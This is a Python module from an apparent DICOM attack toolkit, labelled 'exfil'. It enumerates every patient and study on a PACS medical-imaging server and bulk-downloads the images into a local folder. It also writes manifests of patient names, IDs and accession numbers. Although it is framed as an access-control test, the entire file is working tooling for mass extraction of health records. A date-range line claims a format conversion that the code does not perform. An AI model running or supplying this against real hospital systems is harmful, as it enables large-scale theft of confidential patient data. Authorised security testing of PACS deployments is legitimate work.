"""
exfil — Bulk C-FIND → C-GET study exfiltration.
  python -m dicomtools exfil

Enumerates all patients/studies via C-FIND (patient root), then retrieves
each study via C-GET into a local directory.  Use --dry-run to enumerate
without retrieving.
"""
import argparse
import csv
import json
import sys
from pathlib import Path
from typing import Any

import dicomtools.logger as logger
from dicomtools.version  import BANNER
from dicomtools.target   import parse_target, DicomTarget
from dicomtools.scu.find import c_find
from dicomtools.scu.get  import c_get

try:
    from tabulate import tabulate
    _HAS_TABULATE = True
except ImportError:
    _HAS_TABULATE = False


# ── enumeration ───────────────────────────────────────────────────────────────

def _enumerate(
    target:          DicomTarget,
    timeout:         int,
    patient_filter:  str = "",
    modality_filter: str = "",
    date_filter:     str = "",
    max_studies:     int = 0,
) -> list[dict[str, Any]]:
    """
    Walk PATIENT → STUDY C-FIND tree.
    Returns flat list of study dicts.
    """
    patients = c_find(
        target,
        level   = "patient",
        filters = {"PatientName": patient_filter} if patient_filter else {},
        timeout = timeout,
    )
    logger.LOG.info(f"Found {len(patients)} patient(s)")

    studies_out: list[dict[str, Any]] = []

    for pat in patients:
        pid  = str(getattr(pat, "PatientID",   ""))
        name = str(getattr(pat, "PatientName", ""))

        filters: dict[str, str] = {"PatientID": pid}
        if modality_filter:
            filters["ModalitiesInStudy"] = modality_filter
        if date_filter:
            filters["StudyDate"] = date_filter

        studies = c_find(target, level="study", filters=filters, timeout=timeout)

        for st in studies:
            study_uid = str(getattr(st, "StudyInstanceUID", ""))
            if not study_uid:
                continue

            studies_out.append({
                "PatientID":        pid,
                "PatientName":      name,
                "StudyInstanceUID": study_uid,
                "StudyDate":        str(getattr(st, "StudyDate",        "")),
                "StudyDescription": str(getattr(st, "StudyDescription", "")),
                "AccessionNumber":  str(getattr(st, "AccessionNumber",  "")),
                "Modality":         str(getattr(st, "Modality",         "")),
            })
            logger.LOG.info(
                f"  [STUDY] {name} / {pid}"
                f"  {study_uid[:40]}..."
                f"  {getattr(st, 'StudyDate', '')}"
            )

            if max_studies > 0 and len(studies_out) >= max_studies:
                logger.LOG.warning(f"--max-studies limit ({max_studies}) reached")
                return studies_out

    logger.LOG.success(  # type: ignore[attr-defined]
        f"Enumerated {len(studies_out)} study/studies across {len(patients)} patient(s)"
    )
    return studies_out


# ── retrieval ─────────────────────────────────────────────────────────────────

def _retrieve(
    target:    DicomTarget,
    studies:   list[dict[str, Any]],
    base_dir:  Path,
    timeout:   int,
) -> tuple[int, int]:
    """C-GET each study. Returns (total_ok, total_fail)."""
    total_ok = total_fail = 0
    n = len(studies)

    for i, st in enumerate(studies, start=1):
        uid = st["StudyInstanceUID"]
        out = base_dir / st["PatientID"] / uid
        out.mkdir(parents=True, exist_ok=True)
        logger.LOG.info(f"[{i}/{n}] Retrieving {uid[:40]}...")

        ok, fail = c_get(
            target,
            level      = "study",
            filters    = {"StudyInstanceUID": uid},
            output_dir = str(out),
            timeout    = timeout,
        )
        total_ok   += ok
        total_fail += fail

    return total_ok, total_fail


# ── output formatting ─────────────────────────────────────────────────────────

_COLS = ["PatientID", "PatientName", "StudyDate",
         "Modality", "StudyDescription", "AccessionNumber", "StudyInstanceUID"]


def _write_output(studies: list[dict], fmt: str, out_file: str | None) -> None:
    if fmt == "json":
        text = json.dumps(studies, indent=2)
    elif fmt == "csv":
        import io
        buf = io.StringIO()
        w = csv.DictWriter(buf, fieldnames=_COLS, extrasaction="ignore")
        w.writeheader()
        w.writerows(studies)
        text = buf.getvalue()
    else:  # table
        rows = [[st.get(c, "") for c in _COLS] for st in studies]
        if _HAS_TABULATE:
            text = tabulate(rows, headers=_COLS, tablefmt="simple")
        else:
            text = "\t".join(_COLS) + "\n"
            text += "\n".join("\t".join(r) for r in rows)

    if out_file:
        Path(out_file).write_text(text)
        logger.LOG.info(f"Manifest written to {out_file}")
    else:
        print(text)


# ── main ──────────────────────────────────────────────────────────────────────

def main(argv: list[str] | None = None) -> None:
    print(BANNER, file=sys.stderr)

    parser = argparse.ArgumentParser(
        prog="python -m dicomtools exfil",
        add_help=True,
        description=(
            "Enumerate all studies via C-FIND then retrieve via C-GET.\n\n"
            "Tests whether a PACS enforces access control beyond AET matching.\n"
            "Use --dry-run to enumerate without pulling any data."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("target", help="[CALLED_AET@]host[:port]")

    qry = parser.add_argument_group("query filters")
    qry.add_argument("--patient",    metavar="PATTERN",
                     help="PatientName filter (wildcards ok, e.g. 'SMITH*')")
    qry.add_argument("--modality",   metavar="MOD,...",
                     help="modality filter (e.g. US,CT)")
    qry.add_argument("--date-range", metavar="YYYYMMDD-YYYYMMDD",
                     help="StudyDate range")
    qry.add_argument("--max-studies", type=int, default=0, metavar="N",
                     help="stop after N studies (0=unlimited)")

    ops = parser.add_argument_group("operation")
    ops.add_argument("--dry-run", action="store_true",
                     help="enumerate only — do not retrieve files")
    ops.add_argument("--format",  choices=["table", "csv", "json"], default="table",
                     help="output format for study manifest (default: table)")

    out = parser.add_argument_group("output")
    out.add_argument("-o", "--output-dir", default="./exfil", metavar="DIR",
                     help="directory for retrieved files (default: ./exfil)")
    out.add_argument("--manifest", metavar="FILE",
                     help="write manifest to FILE instead of stdout")

    conn = parser.add_argument_group("connection options")
    conn.add_argument("-aec", "--calling-aet", default="DICOMTOOLS", metavar="AET")
    conn.add_argument("-t",   "--timeout",     type=int, default=60,  metavar="SECS")

    log = parser.add_argument_group("logging")
    log.add_argument("-d", "--debug", action="store_true")
    log.add_argument("--ts",          action="store_true")

    options = parser.parse_args(argv)
    logger.init(timestamps=options.ts, debug=options.debug)

    try:
        target = parse_target(options.target, calling_aet=options.calling_aet)
    except ValueError as exc:
        logger.LOG.error(str(exc))
        sys.exit(1)

    date_filter = ""
    if options.date_range:
        # Convert YYYYMMDD-YYYYMMDD → DICOM date range format
        date_filter = options.date_range.replace("-", "-")

    logger.LOG.info(f"Target   : {target}")
    logger.LOG.info(
        f"Timeout  : {options.timeout}s"
        + (f"  max-studies={options.max_studies}" if options.max_studies else "  max-studies=unlimited")
    )
    if options.patient:
        logger.LOG.info(f"Filter   : PatientName={options.patient!r}")
    if options.modality:
        logger.LOG.info(f"Filter   : Modality={options.modality!r}")
    if options.date_range:
        logger.LOG.info(f"Filter   : StudyDate={options.date_range!r}")
    if options.dry_run:
        logger.LOG.warning("Mode     : dry-run (enumerate only — no files will be retrieved)")
    else:
        logger.LOG.info(f"Output   : {Path(options.output_dir).resolve()}")
    logger.LOG.info(
        f"Manifest : {options.format}"
        + (f"  -> {options.manifest}" if options.manifest else "  -> stdout")
    )

    studies = _enumerate(
        target          = target,
        timeout         = options.timeout,
        patient_filter  = options.patient or "",
        modality_filter = ",".join(options.modality.split(",")) if options.modality else "",
        date_filter     = date_filter,
        max_studies     = options.max_studies,
    )

    if not studies:
        logger.LOG.warning("No studies found.")
        sys.exit(0)

    _write_output(studies, options.format, options.manifest)

    if options.dry_run:
        logger.LOG.info("--dry-run: skipping retrieval")
        sys.exit(0)

    base = Path(options.output_dir)
    base.mkdir(parents=True, exist_ok=True)
    ok, fail = _retrieve(target, studies, base, options.timeout)

    logger.LOG.success(  # type: ignore[attr-defined]
        f"Retrieval complete  ok={ok}  fail={fail}  dest={base.resolve()}"
    )
    sys.exit(0 if fail == 0 else 1)
